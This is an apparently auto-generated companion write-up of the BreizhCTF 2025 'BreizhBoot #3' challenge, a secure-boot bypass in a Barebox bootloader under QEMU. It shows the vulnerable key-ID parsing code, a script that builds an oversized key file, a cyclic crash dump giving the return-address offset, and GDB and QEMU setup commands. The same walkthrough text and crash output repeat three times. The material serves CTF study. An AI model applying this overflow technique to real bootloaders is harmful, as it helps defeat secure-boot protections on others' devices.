# BreizhBoot #3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9682911E507325F8`
> Repository: BreizhCTF/breizhctf-2025
> Original path: hardware/breizh-boot-3/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/hardware/breizh-boot-3/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

breizhsecboot Barebox Command → Buffer Overflow in Key ID → Overwrite Return Address to Return 0 and Bypass Secure Boot Check 1. Identify a buffer overflow (BoF) vulnerability in key ID parsing. 2. Craft a payload to trigger the overflow and determine the offset using the cyclic utility. 3. Attach GDB to QEMU and set a breakpoint in the vulnerable function. 4. DDump QEMU's memory. 5. Analyze the memory dump in Ghidra to find a way to force the function to return 0. 6. Create a controlled overflow payload that overwrites the return address register. Hint: No ASLR: Since this is a bootloader exploit, Address Space Layout Randomization (ASLR) is not present. Consistent Memory Addresses: Remote

## Concept

breizhsecboot Barebox Command → Buffer Overflow in Key ID → Overwrite Return Address to Return 0 and Bypass Secure Boot Check 1. Identify a buffer overflow (BoF) vulnerability in key ID parsing. 2. Craft a payload to trigger the overflow and determine the offset using the cyclic utility. 3. Attach GDB to QEMU and set a breakpoint in the vulnerable function. 4. DDump QEMU's memory. 5. Analyze the memory dump in Ghidra to find a way to force the function to return 0. 6. Create a controlled overflow payload that overwrites the return address register. Hint: No ASLR: Since this is a bootloader exploit, Address Space Layout Randomization (ASLR) is not present. Consistent Memory Addresses: Remote

## Objective

Reproduce the documented solution for BreizhBoot #3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Detailled walkthrough
- Detailled walkthrough (command 2)
- Detailled walkthrough (command 3)
- Other useful commands

## Tools

python, gdb, strings, file, openssl, ghidra, docker

## Phases

### exploitation: Detailled walkthrough

1. Identify BoF in key id parsing In this snippet of code, you can see that the key_id's lenght depends on another stored variable and the lenght isn't checked to be inferior to MAX_BUFF_SIZE. It's a classic BoF! 2. Craft a payload to trigger overflow and identify offset with cyclic utility We identified the overflow, but how to trigger it? The opened file is in fact a public key coded in a custom format. Hopefully, the format is 1. given in the source code; 2. a given python code can convert a

```c
#define MAX_BUFF_SIZE 256
...
char buff[MAX_BUFF_SIZE] = {0};
int fd = open(file_path, O_RDONLY);
uint32_t len_key_id;
...
// len_key_id
read(fd, &len_key_id, 4);
...
// key_id
buff[read(fd, buff, len_key_id)] = '\0';
```

**Expected:** mounted /dev/virtioblk0 on /mnt/virtioblk0
[VERBOSE] &parse_pubkey=0000000092751244
using key: aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaaclaacmaacnaacoaacpaacqaacraacsaactaacuaacvaacwaacxaacyaaczaadbaadcaaddaadeaadfaadgaadhaadiaadjaadkaadlaadmaadnaadoaadpaadqaadraadsaadtaaduaadvaadwaadxaadyaadzaaebaaecaaedaaeeaaefaaegaaehaaeiaaejaaekaaelaaemaaenaaeoaaepaaeqaaeraae 
Unhandled exception: 1 "Instruction access fault"
E [] ra: [] tval: 6461616964616168

sp:  00000000929ff5c0 gp:  0000000000000000 tp:  0000000000000000
t0:  00000000929ff519 t1:  6561617665616175 t2:  6561616465616163
s0:  6461616764616166 s1:  6461616564616164 a0:  0000000000000000
a1:  000000000000000a a2:  0000000000000000 a3:  fffffffffffffffe
a4:  0000000000000000 a5:  00000000927bdf60 a
...
cyclic -l 0x6461616964616168 # ra/return address register        
328

### exploitation: Detailled walkthrough (command 2)

1. Identify BoF in key id parsing In this snippet of code, you can see that the key_id's lenght depends on another stored variable and the lenght isn't checked to be inferior to MAX_BUFF_SIZE. It's a classic BoF! 2. Craft a payload to trigger overflow and identify offset with cyclic utility We identified the overflow, but how to trigger it? The opened file is in fact a public key coded in a custom format. Hopefully, the format is 1. given in the source code; 2. a given python code can convert a

```python
f.write(b"BZH.CERT") # magic bytes :)
f.write(struct.pack("<Q", e))  # rsa_pub_exponent (8 bytes)
f.write(struct.pack("<I", n0inv))  # rsa_n0inv (4 bytes)
f.write(struct.pack("<32I", *rr))  # rsa_rr (128 bytes)
f.write(struct.pack("<32I", *rsa_pub_modulus))  # rsa_pub_modulus (128 bytes)
f.write(struct.pack("<I", len(KEY_ID))) # len_key_id (4 bytes)
f.write(KEY_ID)
```

**Expected:** mounted /dev/virtioblk0 on /mnt/virtioblk0
[VERBOSE] &parse_pubkey=0000000092751244
using key: aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaaclaacmaacnaacoaacpaacqaacraacsaactaacuaacvaacwaacxaacyaaczaadbaadcaaddaadeaadfaadgaadhaadiaadjaadkaadlaadmaadnaadoaadpaadqaadraadsaadtaaduaadvaadwaadxaadyaadzaaebaaecaaedaaeeaaefaaegaaehaaeiaaejaaekaaelaaemaaenaaeoaaepaaeqaaeraae 
Unhandled exception: 1 "Instruction access fault"
E [] ra: [] tval: 6461616964616168

sp:  00000000929ff5c0 gp:  0000000000000000 tp:  0000000000000000
t0:  00000000929ff519 t1:  6561617665616175 t2:  6561616465616163
s0:  6461616764616166 s1:  6461616564616164 a0:  0000000000000000
a1:  000000000000000a a2:  0000000000000000 a3:  fffffffffffffffe
a4:  0000000000000000 a5:  00000000927bdf60 a
...
cyclic -l 0x6461616964616168 # ra/return address register        
328

### exploitation: Detailled walkthrough (command 3)

1. Identify BoF in key id parsing In this snippet of code, you can see that the key_id's lenght depends on another stored variable and the lenght isn't checked to be inferior to MAX_BUFF_SIZE. It's a classic BoF! 2. Craft a payload to trigger overflow and identify offset with cyclic utility We identified the overflow, but how to trigger it? The opened file is in fact a public key coded in a custom format. Hopefully, the format is 1. given in the source code; 2. a given python code can convert a

```bash
qemu-system-riscv64 -M virt -serial stdio -kernel barebox/images/barebox-dt-2nd.img -drive file=fitImage-disk.img,format=raw,id=hd0 -device virtio-blk-device,drive=hd0 -drive file=flag.img,format=raw,media=disk,id=hd1 -device virtio-blk-device,drive=hd1 -m 300M -s -S

gdb-multiarch -q --nh -ex 'set architecture riscv:rv64' -ex 'target remote localhost:1234' -ex 'source ~/Documents/Tools/pwndbg/gdbinit.py'

# In gdb
b * 0x0000000092751244
c
```

**Expected:** mounted /dev/virtioblk0 on /mnt/virtioblk0
[VERBOSE] &parse_pubkey=0000000092751244
using key: aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaaclaacmaacnaacoaacpaacqaacraacsaactaacuaacvaacwaacxaacyaaczaadbaadcaaddaadeaadfaadgaadhaadiaadjaadkaadlaadmaadnaadoaadpaadqaadraadsaadtaaduaadvaadwaadxaadyaadzaaebaaecaaedaaeeaaefaaegaaehaaeiaaejaaekaaelaaemaaenaaeoaaepaaeqaaeraae 
Unhandled exception: 1 "Instruction access fault"
E [] ra: [] tval: 6461616964616168

sp:  00000000929ff5c0 gp:  0000000000000000 tp:  0000000000000000
t0:  00000000929ff519 t1:  6561617665616175 t2:  6561616465616163
s0:  6461616764616166 s1:  6461616564616164 a0:  0000000000000000
a1:  000000000000000a a2:  0000000000000000 a3:  fffffffffffffffe
a4:  0000000000000000 a5:  00000000927bdf60 a
...
cyclic -l 0x6461616964616168 # ra/return address register        
328

### analysis: Other useful commands

Key generation: Disk creation: result

Documented artifact:
# Gen keys
openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:1024
# Sign image
openssl dgst -sha256 -sign private.pem -out signature.bin fitImage
# Convert to BreizhCertificate
python3 convert-pem-to-breizhcertificate.py private.pem pubkey.breizhcertificate

**Expected:** .rwxr-xr-x  8,5M root  5 mars  22:20  fitImage
.rwxr-xr-x   290 root  5 mars  22:31  pubkey.breizhcertificate
.rwxr-xr-x   128 root  5 mars  22:31  signature.bin

### analysis: Other useful commands (command 2)

Key generation: Disk creation: result

Documented artifact:
dd if=/dev/zero of=fitImage-disk.img bs=1M count=10
mkdir -p fs
mkfs.vfat fitImage-disk.img
sudo mount -o loop fitImage-disk.img fs/

sudo cp fitImage fs/
sudo cp signature.bin fs/
sudo cp pubkey.breizhcertificate fs/

sudo umount fs/

**Expected:** .rwxr-xr-x  8,5M root  5 mars  22:20  fitImage
.rwxr-xr-x   290 root  5 mars  22:31  pubkey.breizhcertificate
.rwxr-xr-x   128 root  5 mars  22:31  signature.bin

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `hardware/breizh-boot-3/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/hardware/breizh-boot-3/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
